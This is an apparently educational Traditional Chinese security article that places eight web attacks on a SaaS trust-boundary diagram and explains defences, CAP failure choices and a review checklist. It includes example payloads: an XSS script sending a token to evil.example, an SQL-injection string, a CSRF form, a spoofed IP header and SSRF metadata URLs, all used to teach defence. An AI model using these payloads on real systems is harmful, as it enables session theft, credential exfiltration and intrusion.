---
title: "攻擊發生在哪裡：從系統架構畫出信任邊界與威脅地圖"
---

**你會學到：** 怎麼把任何現代 SaaS 應用抽象成五條 trust boundary（信任邊界）、八大主流攻擊**究竟出現在架構圖的哪個位置**、**每一種攻擊具體是怎麼一步步做到的**、高流量與網路分區如何迫使系統在 **CAP（Fail-Open vs Fail-Closed）** 之間做取捨，以及發 PR 前兩分鐘就能抓出邊界漏洞的檢查習慣。

資安漏洞很少從「密碼學被破解」開始。沒有人會去暴力破解 AES-256 或 SHA-256 來打一個普通的網站。絕大多數的入侵，是因為某一個元件**信任了從「較不可信」元件跨過來的資料**，卻沒有先驗證它的來源、格式或權限。

這條線，就是 **trust boundary**。在談任何防禦工具或 HTTP header 之前，先回到 system design，把整座系統的服務與資料流畫出來。

## 從系統設計抽象化：五站，五條邊界

把框架名稱拿掉，幾乎所有線上 SaaS 都能抽象成同一套多層資料流：**Browser 或 Mobile App** 透過 **Edge / CDN / Ingress** 連到 **Web Frontend（BFF）**，再呼叫 **Core API / Services**；背後接著 **Primary DB、Cache、Object Storage、Message Queue、Secrets/KMS**、**Async Worker** 與 **External services & IdP**：

![Five trust boundaries in a modern web stack](diagram:security-trust-boundaries)

每一條虛線都代表兩側元件不共享相同的身分、權限，也沒有辦法直接檢查對方：

| 邊界 | 跨過去的東西 | 常見的錯誤假設 | 邊界上必須做的驗證 |
| --- | --- | --- | --- |
| 1. Browser → Edge | HTTP request、cookie、header、JSON、上傳檔案 | 「前端表單已經驗證過了。」 | Edge WAF／rate limit、TLS、嚴格 schema 解析、magic bytes 檢查 |
| 2. Edge → Origin | 轉送的請求、`CF-Connecting-IP`／`X-Forwarded-For` | 「打進伺服器的封包一定都經過 CDN。」 | 私有 VPC／outbound-only tunnel／IP 白名單 ＋ origin secret 驗證 |
| 3. Web (BFF) → API | 內部 HTTP／RPC 呼叫、bearer token、參數 | 「UI 已經把沒權限的按鈕藏起來了。」 | Token 驗證、schema 檢查、查詢強制帶 `tenant_id` 驗證所有權 |
| 4. API → Storage | SQL query、object key、檔案 bytes | 「不可變資料列與存好的檔案不會再變。」 | 參數化查詢、最小權限 DB role、trigger 與讀取時 SHA-256 驗證 |
| 5. API → External | 對外抓網址、寄信、webhook、金流呼叫 | 「使用者貼的網址一定指向快速且公開的網站。」 | 連線當下驗解析後 IP、手動追轉址並重驗、設 timeout 與大小上限 |

## 威脅地圖：八大主流攻擊具體是怎麼做到的

把八大 web 資安威脅——連同分散式高流量與網路分區邊界——直接釘在同一張 SaaS 系統設計圖上，資安就不再是一堆零散難背的英文縮寫，每一種攻擊都對應到**特定的服務或資料流箭頭**：

![Universal SaaS architecture map: security threats and traffic / outage / CAP boundaries](diagram:security-threat-map)

以下用**「攻擊者送什麼 → 系統錯在哪 → 發生什麼後果」**的三步驟，把地圖上這八種攻擊具體拆解清楚：

1. **XSS（Cross-Site Scripting，跨站腳本攻擊）——*瀏覽器渲染流*：**
   攻擊者把自己的帳號名稱或留言填成 `<script>fetch("https://evil.example/steal?t="+localStorage.token)</script>`。如果網站沒把 `<` 轉義成純文字 `&lt;`（例如直接塞進 `innerHTML` 或 `dangerouslySetInnerHTML`），而是原封不動拼進 HTML，受害者打開頁面時，瀏覽器會把那段文字當成你網站自己的程式碼執行，悄悄把 `localStorage` 裡的登入 token 寄給攻擊者，或冒充受害者呼叫你的 API。*（[XSS 原理](/blog/xss-from-first-principles)、[Strict CSP](/blog/strict-csp-vs-allowlists)）*

2. **CSRF（Cross-Site Request Forgery，跨站請求偽造）——*瀏覽器 → Edge / BFF cookie 流*：**
   受害者已經登入 `app.example.com`（瀏覽器裡存著 session cookie），接著點進攻擊者的惡意網頁 `evil.example`。該網頁藏著一個 `<form action="https://app.example.com/api/projects/123" method="POST">` 並用 JS 自動送出。瀏覽器看到目標是 `app.example.com`，就會**自動附上受害者的 session cookie**；如果 cookie 沒設 `SameSite=Lax` 且伺服器沒檢查 `Origin`/`Sec-Fetch-Site`，伺服器就會誤以為是本人操作而直接執行。*（[CSRF、CORS 與 SameSite](/blog/csrf-cors-and-samesite)）*

3. **DDoS（Distributed Denial of Service，分散式阻斷服務）、暴力破解與 Origin Bypass（繞過邊緣層）——*網際網路 → Edge → Origin 流*：**
   攻擊者一是動員大量 IP 狂打昂貴的 endpoint（寄登入驗證信、搜尋、上傳）耗光 CPU 與預算；二是從舊 DNS 紀錄或憑證日誌查出你源站伺服器的真實 IP，繞過 CDN 直連進去，並每次請求自填一個假的 `CF-Connecting-IP: 198.51.100.42` header，輕鬆躲過防火牆與 IP 限流。*（[Rate limiting](/blog/rate-limiting-and-abuse-control)、[邊緣層安全](/blog/edge-security-layer)）*

4. **IDOR（Insecure Direct Object Reference，不安全物件直接參考）與授權失效——*Web (BFF) / API Client → Core API 流*：**
   OWASP API 安全榜首。已登入的攻擊者（租戶 B）看到自己專案的 API 是 `GET /v1/projects/proj_102`，於是拿著自己完全合法的登入 token，手動把網址改成 `GET /v1/projects/proj_101`（或從 log／分享連結看到的 UUID）。如果後端只驗了*你是誰*（token 有效），SQL 卻只寫 `SELECT * FROM projects WHERE id = $1`、漏掉 `AND tenant_id = $2`，就會直接把租戶 A 的私密資料吐給 B。*（[AuthN vs AuthZ](/blog/authn-authz-and-idor)）*

5. **SQLi（SQL Injection，SQL 注入）與資料竄改——*API → DB & Object Storage 流*：**
   如果後端直接用字串拼接組 SQL（例如 `"SELECT * FROM users WHERE email = '" + input + "'"`），攻擊者在輸入框填進 `' OR '1'='1' --`，就能改寫整條 SQL 條件，直接繞過登入或倒出整張資料表。更廣義的**資料竄改**則是程式 bug 或權限過大的 DB 帳號覆寫不可變歷史紀錄，或物件儲存裡的檔案被偷換卻沒做 SHA-256 驗證。*（[資料庫層完整性](/blog/database-level-integrity)）*

6. **惡意檔案上傳與解壓縮炸彈——*API → Async Worker → Storage 流*：**
   前端的 `<input accept="image/png">` 用一行 `curl` 就能繞過。攻擊者把惡意 HTML／JS 檔改名成 `logo.png`（MIME 偽造），或在 SVG 圖片的 XML 裡偷塞 `<script>` 上傳；若伺服器只看檔名而不驗二進位檔頭（magic bytes）與淨化 SVG，瀏覽器打開該檔案時就會執行攻擊腳本。或者上傳壓縮後只有 50 KB、標頭卻宣告 50,000 × 50,000 像素的 PNG，圖片 worker 一解壓就瞬間吃掉數 GB 記憶體而 OOM（記憶體耗盡）當機。*（[處理不可信上傳](/blog/handling-untrusted-uploads)）*

7. **SSRF（Server-Side Request Forgery，伺服器端請求偽造）與偽造 Webhook——*API ↔ External Services 雙向流*：**
   - **SSRF（出站攻擊）：** 當你的網站提供「貼網址產生連結預覽／抓網站頭像」功能時，攻擊者不貼一般網站，改貼 `http://169.254.169.254/latest/meta-data/`（雲端主機內建的憑證介面）或 `http://127.0.0.1:6379`（內網 Redis）。後端從內網幫他發請求並把回應吐出來，等於替攻擊者偷走雲端 IAM 憑證或探測自家內網。*（[防禦 SSRF](/blog/preventing-ssrf)）*
   - **偽造 Webhook（入站攻擊）：** 金流或寄信服務通知你時打的是公開網址（如 `POST /v1/webhooks/stripe`）且不帶登入 cookie。網路上任何猜到這條網址的人都能用 `curl` 送一包假的 `"payment.succeeded"` JSON 進來——除非伺服器對原始 bytes 驗證供應商的密碼學簽章。*（[Webhook 安全](/blog/webhook-security)）*

8. **供應鏈攻擊與密鑰外洩（Supply Chain & Secret Leaks）——*建置與部署管線（CI/CD）*：**
   工程師不小心把含資料庫密碼或 API key 的 `.env` commit 進 git（就算下一個 commit 刪掉，歷史紀錄裡依然留著）；或是某個遭劫持的 npm／PyPI 套件在 CI 跑安裝時執行惡意 `postinstall` 腳本，在第一個正式使用者請求進來之前就把部署密鑰偷走。*（[密鑰管理](/blog/secrets-management)、[供應鏈安全](/blog/supply-chain-security)）*

## 高流量衝擊、網路分區與 CAP：可用性本身就是資安

在 microservice 或分散式 SaaS 架構裡，資安（機密性、完整性、**可用性**）與可靠度無法切割。架構圖上的每條箭頭都是不可靠的網路，每個 service 都必須假設自己隨時會遇到**短時間極高流量、封包遺失、網路分區與機器突然中斷**——不論起因是惡意 DDoS 或故障引發的重試風暴。

當網路分區（**CAP** 裡的 **P**）發生時，每道防線都必須在**一致性（Fail-Closed，寧可拒絕）**與**可用性（Fail-Open，優先服務）**之間明確選邊：

| 邊界／故障情境 | 處理錯誤的後果 | 建議的 CAP 選擇與防護設計 |
| --- | --- | --- |
| **A. 短時間極高流量與重試風暴** | 單一慢服務吃乾執行緒／DB 連線池，連鎖拖垮整座 SaaS | Edge／Ingress 吸收洪峰、回 `429`/`503`＋`Retry-After` 實施 backpressure、用有上限的 **Message Queue** 緩衝重工作，並設 timeout 與 **Circuit Breaker** |
| **B. AuthN / AuthZ / KMS / 主資料庫網路分區** | 無法驗證權限卻放行，直接釀成跨租戶外洩 | **CP（Fail-Closed）：** 回 `503 Service Unavailable`，故障期間絕不跳過 token、租戶權限或簽章驗證 |
| **B. Rate-Limit 快取（Redis）網路分區** | 快取短暫重啟就把所有正常付費客戶擋在門外 | **AP（Fail-Open ＋ Edge 兜底）：** 應用層先放行並觸發高優先告警，靠最前端 Edge 限流頂住明顯洪峰 |
| **C. 封包遺失、機器中斷與重試** | 重試的寫入、job 或 webhook 導致重複扣款或狀態錯亂 | 所有寫入與消費者做成**冪等（Idempotent）**：寫入帶 `Idempotency-Key`，Webhook 與 job 在同一個 DB transaction 內做 `UNIQUE` 去重 |

## 發 PR 前的兩分鐘習慣

每次新增路由、外部串接或儲存路徑前，花兩分鐘問四個問題：

1. **這筆資料跨過了架構圖上的哪個服務與邊界？**
2. **那條邊界對應到八大攻擊鏈與 CAP 故障模式中的哪幾種？** 假設攻擊者手刻每一個 header、檔名與網址，且下游網路隨時會丟包或爆量。
3. **跨過邊界後，靠哪個硬性機制驗證？** 明確寫出名字：簽章驗證、Zod／JSON schema parse、`WHERE tenant_id = $2`、magic bytes、SHA-256 或 DB trigger。
4. **如果這一層破了或發生網路分區，下一層怎麼接手？** 事先想清楚退路與 fail-open／fail-closed 規則，才能分辨這只是小故障還是整站外洩。

> [!PRINCIPLE] 核心原則
> 信任到邊界為止。先把每個新功能放回通用 SaaS 架構圖上，推演攻擊者怎麼濫用每一站，再在邊界當下親自驗證身分、格式與授權，不要假設上一站已經幫你檢查好了。
